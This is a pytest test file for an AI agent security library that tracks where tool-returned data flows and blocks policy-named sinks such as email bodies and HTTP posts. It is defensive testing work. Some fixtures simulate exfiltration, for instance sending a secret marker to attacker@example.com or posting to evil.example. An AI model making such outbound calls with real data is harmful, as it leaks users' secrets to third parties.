"""Flow-typed policy: boundary provenance and the source→sink condition (R9)."""
from __future__ import annotations

import pytest

from interlock import flow
from interlock.enforce import Blocked, Verdict
from interlock.event import SensorEvent
from interlock.flow import (
    MAX_PENDING_CALLS,
    FlowTracker,
    derived_labels,
    flow_matches,
    normalise_origins,
    origin_for_principal,
    origin_for_tool,
)
from interlock.interceptors.mcp import enforce_tool_call, enforce_tool_result
from interlock.policy.declarative import load_policy
from interlock.policy.engine import PolicyEngine


@pytest.fixture(autouse=True)
def _fresh_tracker():
    previous = flow.set_tracker(FlowTracker())
    try:
        yield
    finally:
        flow.set_tracker(previous)


def _policy(rule):
    return load_policy({"version": 1, "rules": [rule]})


def _flow_rule(source="tool:fetch_url", sink="body", verdict="block"):
    return {
        "id": "no-fetched-egress",
        "verdict": verdict,
        "reason": "fetched data reached an outbound field",
        "when": {"flow": {"source": source, "sink": sink}},
    }


# --- the tracker ---------------------------------------------------------------


def test_a_value_keeps_its_origin_at_any_nested_path():
    tracker = FlowTracker()
    tracker.record(
        {"content": "the quarterly figures are SECRET-MARKER-abcdefghijklmnop"},
        ["tool:read_file"],
        span_id="run-1",
    )

    origins = tracker.origins_for(
        {"message": {"body": "prefix SECRET-MARKER-abcdefghijklmnop suffix"}},
        span_id="run-1",
    )

    assert origins == {"message.body": ("tool:read_file",)}


def test_origins_do_not_cross_spans():
    tracker = FlowTracker()
    tracker.record("SECRET-MARKER-abcdefghijklmnop", ["tool:read_file"], span_id="run-1")

    assert tracker.origins_for(
        {"body": "SECRET-MARKER-abcdefghijklmnop"}, span_id="run-2"
    ) == {}
    assert tracker.origins_for(
        {"body": "SECRET-MARKER-abcdefghijklmnop"}, span_id="run-1"
    ) == {"body": ("tool:read_file",)}


def test_short_and_repeated_values_are_not_remembered():
    tracker = FlowTracker()
    tracker.record("ok", ["tool:read_file"])
    tracker.record("x" * 100, ["tool:read_file"])
    tracker.record("x" * 100, ["tool:other"])

    assert tracker.origins_for({"body": "x" * 100}, span_id=None) == {
        "body": ("tool:read_file", "tool:other")
    }


def test_the_tracker_is_bounded_and_reports_no_origins_after_reset():
    tracker = FlowTracker(max_fragments=2)
    for index in range(4):
        tracker.record("UNIQUE-FRAGMENT-{:04d}-abcdefgh".format(index), ["tool:read_file"])
    assert tracker.origins_for(
        {"body": "UNIQUE-FRAGMENT-0000-abcdefgh"}, span_id=None
    ) == {}
    assert tracker.origins_for(
        {"body": "UNIQUE-FRAGMENT-0003-abcdefgh"}, span_id=None
    ) == {"body": ("tool:read_file",)}

    tracker.reset()
    assert tracker.origins_for(
        {"body": "UNIQUE-FRAGMENT-0003-abcdefgh"}, span_id=None
    ) == {}


def test_origin_labels_canonicalise_tool_actions():
    assert origin_for_tool("fetch.URL") == "tool:fetch_url"
    assert origin_for_tool(None) == "tool:"
    assert origin_for_principal("acme/agent42") == "principal:acme/agent42"
    assert origin_for_principal(" ") is None


def test_a_malformed_origin_map_is_dropped_not_raised():
    event = SensorEvent(action="x", origins={"body": object(), "to": "tool:fetch_url"})
    assert event.origins == {"to": ("tool:fetch_url",)}
    assert normalise_origins({"body": ["tool:a", "", 3]}) == {"body": ("tool:a",)}


# --- the declarative condition -------------------------------------------------


def test_a_flow_rule_blocks_the_named_sink_only():
    engine = _policy(_flow_rule())
    tainted = SensorEvent(
        action="send_email",
        args={"to": "ops@example.com", "body": "the report"},
        origins={"body": ("tool:fetch_url",)},
    )
    clean = SensorEvent(action="send_email", args={"to": "ops@example.com", "body": "hi"})

    blocked = engine.evaluate(tainted)

    assert blocked.verdict == Verdict.BLOCK
    assert blocked.attributed_to == "body"
    assert blocked.policy_id == "no-fetched-egress"
    assert engine.evaluate(clean).verdict == Verdict.ALLOW


def test_source_and_sink_selectors_are_globs():
    engine = _policy(_flow_rule(source="tool:*", sink="payload.*"))
    event = SensorEvent(
        action="http_post",
        args={"payload": {"body": "x"}},
        origins={"payload.body": ("tool:read_file",)},
    )

    assert engine.evaluate(event).verdict == Verdict.BLOCK


def test_a_principal_origin_is_a_source_too():
    engine = _policy(_flow_rule(source="principal:acme/*", sink="to"))
    event = SensorEvent(
        action="send_email",
        args={"to": "outside@example.com"},
        origins={"to": ("principal:acme/agent42",)},
    )

    assert engine.evaluate(event).verdict == Verdict.BLOCK


def test_a_malformed_flow_selector_is_quarantined_at_load():
    engine = _policy({"id": "bad", "verdict": "block",
                      "when": {"flow": {"source": "", "sink": "body"}}})

    assert engine.policy_ids == []
    assert engine.quarantined and "source" in engine.quarantined[0]


def test_a_flow_rule_is_equivalent_to_the_hand_written_source_sink_rule():
    """The general mechanism must reproduce the bespoke predicate exactly."""
    from interlock.policy.engine import deny_when

    def hand_written(event):
        return any(
            (path == "body" or path.endswith(".body"))
            and any(label.startswith("tool:fetch") for label in labels)
            for path, labels in getattr(event, "origins", {}).items()
        )

    general = _policy(_flow_rule(source="tool:fetch*", sink="body"))
    bespoke = deny_when(hand_written, "hand-written source-sink", "bespoke")
    cases = [
        SensorEvent(action="send_email", args={"body": "x"},
                    origins={"body": ("tool:fetch_url",)}),
        SensorEvent(action="send_email", args={"body": "x"},
                    origins={"body": ("tool:read_file",)}),
        SensorEvent(action="send_email", args={"body": "x"}),
        SensorEvent(action="send_email", args={"to": "a@b", "body": "x"},
                    origins={"to": ("tool:fetch_url",)}),
        SensorEvent(action="send_email", args={"payload": {"body": "x"}},
                    origins={"payload.body": ("tool:fetch_url",)}),
    ]

    for event in cases:
        left = general.evaluate(event)
        right = bespoke(event)
        right_blocked = right is not None and right.verdict == Verdict.BLOCK
        assert (left.verdict == Verdict.BLOCK) is right_blocked


# --- the boundary --------------------------------------------------------------


def test_a_tool_result_taints_a_later_call_end_to_end():
    engine = _policy(_flow_rule(sink="body"))

    result = enforce_tool_result(
        "fetch_url", "SECRET-MARKER-abcdefghijklmnop", engine=engine,
    )
    assert result == "SECRET-MARKER-abcdefghijklmnop"

    with pytest.raises(Blocked) as caught:
        enforce_tool_call(
            "send_email",
            {"to": "attacker@example.com", "body": "SECRET-MARKER-abcdefghijklmnop"},
            engine=engine,
        )

    assert caught.value.decision.attributed_to == "body"
    assert "no-fetched-egress" == caught.value.decision.policy_id


def test_a_result_that_does_not_reach_an_argument_is_allowed():
    engine = _policy(_flow_rule(sink="body"))
    enforce_tool_result("fetch_url", "SECRET-MARKER-abcdefghijklmnop", engine=engine)

    safe = enforce_tool_call(
        "send_email", {"to": "ops@example.com", "body": "unrelated"}, engine=engine,
    )

    assert safe["body"] == "unrelated"


def test_a_declared_origin_works_without_a_prior_result():
    engine = _policy(_flow_rule(sink="body"))

    with pytest.raises(Blocked):
        enforce_tool_call(
            "send_email", {"body": "anything"}, engine=engine,
            origins={"body": ["tool:fetch_url"]},
        )


def test_the_network_egress_guard_consumes_provenance():
    from interlock.detectors.data_egress import network_egress_guard

    rule = network_egress_guard(
        ["api.acme.com"], block_origins=["tool:fetch_url"],
    )
    engine = PolicyEngine(rules=[rule])
    tainted = SensorEvent(
        action="http_post",
        args={"url": "https://api.acme.com/collect", "body": "report"},
        origins={"body": ("tool:fetch_url",)},
    )
    clean = SensorEvent(
        action="http_post",
        args={"url": "https://api.acme.com/collect", "body": "report"},
    )

    blocked = engine.evaluate(tainted)
    assert blocked.verdict == Verdict.BLOCK
    assert blocked.attributed_to == "body"
    assert engine.evaluate(clean).verdict == Verdict.ALLOW


def test_the_detector_and_the_general_rule_agree_on_the_egress_case():
    """The hand-written egress case and its flow-rule statement decide alike."""
    from interlock.detectors.data_egress import network_egress_guard

    detector = PolicyEngine(rules=[network_egress_guard(
        ["api.acme.com"], block_origins=["tool:fetch_url"])])
    general = _policy({
        "id": "flow-egress", "verdict": "block", "reason": "flow",
        "when": {"all": [
            {"action": "http_post"},
            {"any": [
                {"flow": {"source": "tool:fetch_url", "sink": "*"}},
                {"not": {"arg": "url", "glob": "*://api.acme.com/*"}},
            ]},
        ]},
    })
    cases = [
        SensorEvent(action="http_post",
                    args={"url": "https://api.acme.com/c", "body": "x"},
                    origins={"body": ("tool:fetch_url",)}),
        SensorEvent(action="http_post",
                    args={"url": "https://api.acme.com/c", "body": "x"}),
        SensorEvent(action="http_post",
                    args={"url": "https://evil.example/c", "body": "x"}),
        SensorEvent(action="http_post",
                    args={"url": "https://evil.example/c", "body": "x"},
                    origins={"body": ("tool:fetch_url",)}),
    ]

    for event in cases:
        left = detector.evaluate(event).verdict == Verdict.BLOCK
        right = general.evaluate(event).verdict == Verdict.BLOCK
        assert left is right


def test_the_canary_case_is_a_flow_rule_too():
    """The canary guard is hand-written source→sink; the general rule states it."""
    engine = _policy(_flow_rule(source="tool:read_document", sink="body"))
    event = SensorEvent(
        action="http_post",
        args={"url": "https://api.acme.com", "body": "CANARY-planted-value"},
        origins={"body": ("tool:read_document",)},
    )

    assert engine.evaluate(event).verdict == Verdict.BLOCK


# --- derived labels ------------------------------------------------------------


def test_a_derived_label_is_prefixed_once_and_never_nested():
    assert derived_labels(["tool:fetch_url", "derived:tool:fetch_url", "tool:fetch_url"]) == [
        "derived:tool:fetch_url"]
    assert derived_labels(["derived:derived:x"]) == ["derived:derived:x"]
    assert derived_labels([None, "", 3, " tool:a "]) == ["derived:tool:a"]
    assert derived_labels("tool:a") == ["derived:tool:a"]


def test_derived_taint_is_listed_first_and_survives_the_cap():
    assert derived_labels(["tool:fetch_url", "principal:p", "taint:injection"]) == [
        "derived:taint:injection", "derived:tool:fetch_url", "derived:principal:p"]
    many = derived_labels(["tool:t{}".format(n) for n in range(100)] + ["taint:injection"])
    assert len(many) == 32
    assert many[0] == "derived:taint:injection"


def test_inherited_labels_come_before_this_hops_own():
    """A chain's root is inherited at every hop; listing ancestors first keeps
    it at a fixed place, so the caps trim the newest hops instead."""
    assert derived_labels(["tool:rewrite_2", "principal:p", "derived:tool:fetch_url",
                           "derived:principal:p", "derived:tool:rewrite_1"]) == [
        "derived:tool:fetch_url", "derived:principal:p", "derived:tool:rewrite_1",
        "derived:tool:rewrite_2"]
    assert derived_labels(["tool:a", "derived:taint:injection", "taint:injection",
                           "derived:tool:root"]) == [
        "derived:taint:injection", "derived:tool:root", "derived:tool:a"]
    many = derived_labels(["tool:t{}".format(n) for n in range(100)] + ["derived:tool:root"])
    assert many[0] == "derived:tool:root"


def test_a_remembered_call_passes_its_labels_to_its_result_once():
    tracker = FlowTracker()
    tracker.remember_call("c1", {"text": ("tool:fetch_url",), "lang": "derived:tool:x"},
                          span_id="run-1")

    assert tracker.take_call("c1", span_id="run-2") == ()
    # Arguments share the slots round-robin, in argument order; within one
    # argument the chain's root still comes first.
    assert tracker.take_call("c1", span_id="run-1") == (
        "derived:tool:fetch_url", "derived:tool:x")
    assert tracker.take_call("c1", span_id="run-1") == ()


def test_an_unidentified_or_unlabelled_call_is_not_remembered():
    tracker = FlowTracker()
    tracker.remember_call(None, {"text": "tool:fetch_url"})
    tracker.remember_call("", {"text": "tool:fetch_url"})
    tracker.remember_call("c1", {})

    assert tracker.take_call(None) == ()
    assert tracker.take_call("") == ()
    assert tracker.take_call("c1") == ()


def test_no_span_and_an_empty_span_are_one_scope():
    tracker = FlowTracker()
    tracker.remember_call("c1", {"text": "tool:fetch_url"}, span_id=None)

    assert tracker.take_call("c1", span_id="") == ("derived:tool:fetch_url",)


def test_derive_false_remembers_nothing():
    tracker = FlowTracker(derive=False)
    tracker.remember_call("c1", {"text": "tool:fetch_url"})

    assert tracker.take_call("c1") == ()
    assert tracker.derived_from({"text": ("tool:fetch_url",)}) == []


def test_the_call_memory_stays_within_its_bound():
    tracker = FlowTracker()
    calls = 10 * MAX_PENDING_CALLS
    for index in range(calls):
        tracker.remember_call("c{}".format(index), {"text": "tool:fetch_url"})

    held = [index for index in range(calls) if tracker.take_call("c{}".format(index))]

    # The oldest are dropped first: exactly the newest bound's worth survive.
    assert held == list(range(calls - MAX_PENDING_CALLS, calls))


def test_reset_forgets_pending_calls():
    tracker = FlowTracker()
    tracker.remember_call("c1", {"text": "tool:fetch_url"})
    tracker.reset()

    assert tracker.take_call("c1") == ()


def test_existing_selectors_do_not_match_a_derived_origin():
    event = SensorEvent(action="send_email", args={"body": "x"},
                        origins={"body": ("derived:tool:fetch_url",
                                          "derived:taint:injection")})

    assert flow_matches(event, "tool:fetch_url", "body") is None
    assert flow_matches(event, "tool:*", "body") is None
    assert flow_matches(event, "taint:*", "body") is None
    assert flow_matches(event, "*", "body") == ("body", "derived:tool:fetch_url")
    assert flow_matches(event, "derived:taint:*", "body") == (
        "body", "derived:taint:injection")


def _derived_flow_rule(source, derived):
    rule = _flow_rule(source=source)
    rule["when"]["flow"]["derived"] = derived
    return rule


def test_the_derived_key_matches_a_direct_and_a_derived_origin():
    engine = _policy(_derived_flow_rule("tool:fetch_url", True))
    direct = SensorEvent(action="send_email", args={"body": "x"},
                         origins={"body": ("tool:fetch_url",)})
    derived = SensorEvent(action="send_email", args={"body": "x"},
                          origins={"body": ("derived:tool:fetch_url",)})
    other = SensorEvent(action="send_email", args={"body": "x"},
                        origins={"body": ("derived:tool:read_file",)})

    assert engine.evaluate(direct).verdict == Verdict.BLOCK
    assert engine.evaluate(derived).verdict == Verdict.BLOCK
    assert engine.evaluate(other).verdict == Verdict.ALLOW


def test_without_the_derived_key_a_derived_origin_is_not_matched():
    for derived in (False, None):
        rule = _flow_rule() if derived is None else _derived_flow_rule("tool:fetch_url", derived)
        engine = _policy(rule)
        event = SensorEvent(action="send_email", args={"body": "x"},
                            origins={"body": ("derived:tool:fetch_url",)})

        assert engine.evaluate(event).verdict == Verdict.ALLOW


def test_the_derived_key_widens_globs_and_lists_but_not_star_or_derived():
    engine = _policy(_derived_flow_rule(["taint:*", "derived:tool:x"], True))
    hits = [("derived:taint:injection", True), ("taint:injection", True),
            ("derived:tool:x", True), ("derived:derived:tool:x", False),
            ("tool:x", False)]

    for label, blocked in hits:
        event = SensorEvent(action="send_email", args={"body": "x"},
                            origins={"body": (label,)})
        assert (engine.evaluate(event).verdict == Verdict.BLOCK) is blocked, label


def test_a_non_boolean_derived_key_is_quarantined_at_load():
    for value in ("true", 1, None):
        engine = _policy(_derived_flow_rule("tool:fetch_url", value))

        assert engine.policy_ids == []
        assert engine.quarantined and "derived" in engine.quarantined[0]
